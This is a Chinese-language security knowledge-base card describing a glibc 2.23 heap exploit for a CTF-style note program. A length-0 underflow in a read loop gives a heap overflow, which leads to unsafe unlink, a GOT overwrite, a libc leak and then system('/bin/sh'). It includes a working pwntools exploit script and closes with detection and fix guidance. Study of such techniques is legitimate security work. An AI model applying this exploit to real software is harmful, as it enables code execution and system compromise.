---
id: binary-pwn-heap-size-zero-underflow-read-loop-unlink-got
title: 笔记长度设为 0 触发读取循环 size-1 无符号下溢：编辑时逐字节读到分隔符造成堆溢出，伪造 chunk unlink 改全局指针打 GOT
type: scenario
domain: binary
path: binary/pwn/heap
technique: size-minus-one-unsigned-underflow-read-loop-unlink-got
tags:
- pwn
- heap
- glibc-2.23
- unsigned-underflow
- read-loop
- heap-overflow
- unsafe-unlink
- got
- libc-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:44:56+08:00'
  notes: 已对照原文核对（原文无图片）：读取循环 a2-1 无符号下溢（长度 0）、编辑复用存储长度再次进入循环形成堆溢出、伪造 fd/bk=ptr-0x18/ptr-0x10 通过 FD->bk==P 校验后改写全局指针、GOT 泄露与 atoi->system 链均与原文一致。核对中修正了卡内两处表述：glibc 2.23 的 unlink 已有 FD->bk==P && BK->fd==P 校验（原文亦写明该步），伪造 fd/bk 正是为过校验，2.27+ 增加的是 chunk size 与 prev_size 一致性检查；下溢点改为按无符号比较描述。原文未标注受影响版本（glibc 2.23 为题目环境），affected_versions 省略正确。
url: /docs/binary/pwn/heap/binary-pwn-heap-size-zero-underflow-read-loop-unlink-got/
draft: false
kb_aliases:
- size-1 无符号下溢
- 长度减一下溢
- size=0 无限读取
- read 循环下溢堆溢出
- unsafe unlink 变体
- 全局指针数组劫持
- 逐字节读循环溢出
---

## 一句话结论

笔记管理程序的读取函数用 `for (i = 0; a2 - 1 > i; ++i)` 逐字节读到分隔符，`a2` 为长度参数、与无符号循环变量 `i` 比较时按无符号处理：把笔记长度设为 0 时 `a2 - 1` 下溢成 `SIZE_MAX`，循环上界消失；之后编辑该笔记时按存储的 0 长度再次进入同一循环，写入远超 chunk 大小的数据形成堆溢出，再伪造 chunk 的 `fd/bk` 指向全局指针数组，free 相邻块触发 unsafe unlink 把全局指针改到 GOT，即可泄露 libc 并覆写 `atoi`/`free` 为 `system`。

## 原理

- **下溢点**：循环条件 `a2 - 1 > i` 中 `a2` 为长度参数、`i` 为 `unsigned __int64`，比较按无符号进行；当 `a2 == 0` 时 `a2 - 1` 被当成 `0xFFFFFFFFFFFFFFFF`，对任何实际写入的 i 恒真；循环只在读到分隔符（如换行）时 break，因此实际写入长度完全由输入内容决定，没有与 chunk 大小挂钩。
- **两次进入同一循环**：创建笔记时允许长度为 0（`malloc(0)` 得到最小 0x20 chunk，存入的长度字段为 0）；编辑笔记时程序复用存储的长度 0 调用同一读取函数，攻击者发送超长内容即可越界覆盖后续 chunk 头，形成可控堆溢出。
- **unsafe unlink 与校验绕过**：glibc 2.23 的 `unlink` 在改写前会校验 `FD->bk == P && BK->fd == P`，直接乱写 fd/bk 会被 `corrupted double-linked list` 拦住。绕过方法是利用全局指针数组：让某个笔记指针 `ptr` 正好指向伪造块 P（即 `*ptr == P`），取 `fd = ptr-0x18`、`bk = ptr-0x10`，则 `FD->bk = *(ptr) = P`、`BK->fd = *(ptr) = P` 均通过校验；随后 `FD->bk = BK`、`BK->fd = FD` 最终把 `*ptr` 改写成 `ptr-0x18`，获得指向全局数据区的可控指针。同时把伪造块物理后继 chunk 的 `prev_size` 改成伪造块大小、清掉 `PREV_INUSE`，free 后继 chunk 时向后合并即触发该 unlink。
- **任意写与 GOT**：No PIE、Partial RELRO 下全局指针数组与 GOT 地址固定。unlink 后用被改写的笔记指针覆盖全局数组，把某两条目分别指向 `free@got`、`atoi@got` 等；通过编辑笔记写入 `free@got = puts@plt`，再 delete 一个参数为 `atol@got` 的笔记，实际执行 `puts(atol@got)` 泄露 libc；最后写 `atoi@got = system`，菜单输入 `/bin/sh` 时经 `atoi` 转换直接作为 `system` 参数执行。
- **写入长度的小坑**：编辑 GOT 时若用 `sendline(p64(addr))`，追加的换行/终止符会写到目标地址后一字节，可能破坏相邻数据；原文用 `p64(...)[:-1]` 配合 `sendafter`/`sendline` 精确控制最后一字节。

## 触发条件

- 读取函数以用户可控的无符号长度减一作为循环上界，且长度 0 未被拒绝。
- 编辑操作复用创建时存储的长度（0）重新调用读取函数，或存在等价的“按旧长度再读”路径。
- 全局指针数组中存在指向伪造块的条目（用于通过 `FD->bk == P && BK->fd == P` 校验），No PIE、Partial RELRO，全局指针数组与 GOT 地址固定。
- 程序提供增删改查菜单，能按索引 free 相邻 chunk 触发合并。

## 利用步骤

1. 确认读取函数：反汇编编辑/创建功能，找到 `for (i = 0; len - 1 > i; ++i) read(0, &byte, 1)` 形态，且长度参数可为 0。
2. 布局：创建两个小笔记（长度 0）和一个较大笔记；长度 0 的 chunk 为 0x20，编辑时可越界写入后续 chunk。
3. 编辑第一个笔记，写入伪造 chunk（`prev_size=0`、`size=0x30`、`fd=ptr-0x18`、`bk=ptr-0x10`），并把下一 chunk 的 `prev_size`/`size` 改为伪造值、清 `PREV_INUSE`（如 `0x30`/`0x90`）。
4. free 该相邻 chunk，触发 unsafe unlink；全局指针数组被改写为指向 `ptr-0x18` 附近，此后编辑对应笔记即对全局区/任意地址写。
5. 改写全局指针数组条目，使两个笔记分别指向 `free@got` 与 `atol@got`；向 `free@got` 写入 `puts@plt`，free 指向 `atol@got` 的笔记泄露 libc 基址。
6. 计算 `system`；把 `atoi@got` 改成 `system`，菜单输入 `/bin/sh` 起 shell。
7. 若程序在 `free` 前有大小校验，改用 `malloc_consolidate` 等不经过 free 的 unlink 触发方式，或换打 `__free_hook`。

## PoC

原文 exp 关键骨架（glibc 2.23、No PIE、Partial RELRO；偏移按目标二进制重算，未在本机复跑）：

```python
def add(size, content):
    io.sendlineafter("option--->>\n", "1")
    io.sendlineafter("length of the note content", str(size))
    io.sendlineafter("Input the note content:\n", content)

def edit(idx, content):
    io.sendlineafter("option--->>\n", "3")
    io.sendlineafter("Input the id of the note:\n", str(idx))
    io.sendlineafter("Input the new content:\n", content)

def delete(idx):
    io.sendlineafter("option--->>\n", "4")
    io.sendlineafter("Input the id of the note:\n", str(idx))

# 长度 0 的笔记：创建后 stored_len=0，编辑时触发 len-1 下溢
add(0, b'a'*8)          # idx0，0x20 chunk
add(0, b'b'*8)          # idx1
add(0x80, b'c'*0x80)    # idx2

ptr = 0x6020c8          # 全局指针数组附近地址，按目标调整
payload  = p64(0) + p64(0x30) + p64(ptr-0x18) + p64(ptr-0x10)
payload  = payload.ljust(0x30, b'a')
payload += p64(0x30) + p64(0x90)   # 下一 chunk 的 prev_size/size，P=0
edit(0, payload)
delete(2)               # unsafe unlink

# unlink 后经被改写指针任意写：free@got=puts@plt，free(atol@got) 泄 libc
edit(0, b'a'*0x18 + p64(ptr+8) + p64(elf.got['free']))
edit(1, p64(elf.plt['puts'])[:-1])
edit(0, p64(elf.got['atol']))
delete(1)
atol = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = atol - libc.symbols['atol']

edit(0, p64(elf.got['atoi']))
edit(1, p64(libc_base + libc.symbols['system'])[:-1])
io.sendline(b"/bin/sh;#")
```

## 变体与关联

- **同 unlink sink 的固定长度溢出**：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（modify 固定 `read(0x200)` 溢出 → 伪造 chunk → chunks 数组 → GOT），本卡的区别在入口原语：长度 0 导致读取循环上界下溢，写入长度不受 chunk 大小约束。
- **同类长度下溢/绕过**：[[binary-pwn-heap-abs-intmin-length-bypass-bss-fake-chunk-tcache-got]]（abs(INT_MIN) 长度校验绕过）、[[binary-pwn-stack-negative-one-length-uint8-truncation-oob-copy]]（栈上长度减一/截断越界）。
- **其它 unlink 触发**：off-by-null 清 PREV_INUSE（[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]）、malloc_consolidate 触发 unlink（[[binary-pwn-heap-malloc-consolidate-unlink-overlapping-via-malloc]]）。
- **边界**：长度 0 被拒绝、循环写成 `i < a2`、或读取按 chunk 实际大小截断时本原语不成立；glibc 2.27+ 在 unlink 中增加 chunk size 与 prev_size 的一致性检查，需额外伪造 size 字段才能复用该链。

## 检测与防御

- **修复根因**：长度必须为正且与分配大小一致；循环上界用 `i < len`，避免 `len-1` 下溢；编辑时按记录的真实 chunk 大小截断读取；free 后置空指针。
- **加固**：升级 glibc（unlink 完整性检查、tcache/safe-linking）；Full RELRO + PIE 使 GOT/全局数组不可固定定位。
- **检测**：长度为 0 的笔记被编辑并写入超长内容；堆块头 `fd/bk` 指向全局数据区/GOT 附近；GOT 项在运行期被改写；free 时出现 `corrupted double-linked list` 等异常。
- **测试侧提醒**：本卡为授权环境的堆利用方法，地址、长度与 glibc 版本必须按目标二进制重新确认。
